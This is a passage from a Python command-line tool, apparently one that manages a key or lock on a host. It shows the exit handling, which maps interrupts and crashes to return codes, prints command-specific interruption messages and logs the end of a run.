        code = stop.code if isinstance(stop.code, int) else (0 if stop.code is None else 1)
    except KeyboardInterrupt:
        if CFG['command'] in ('cp-trap', 'cp-rollback'):
            final("INTERRUPTED (rc=130). The state of the key is not confirmed: in doubt run "
                  "cp-rollback.")
        elif CFG['command'] == 'cp-force':
            final("INTERRUPTED (rc=130). The lock is not confirmed - look at the sessions: "
                  "sessions.")
        else:
            final("INTERRUPTED (rc=130). Nothing was changed on the host.")
        code = 130
    except Exception as exc:
        run_crashed(exc)
        code = 1
    log_end(code, CFG['argument'])
    sys.exit(code)
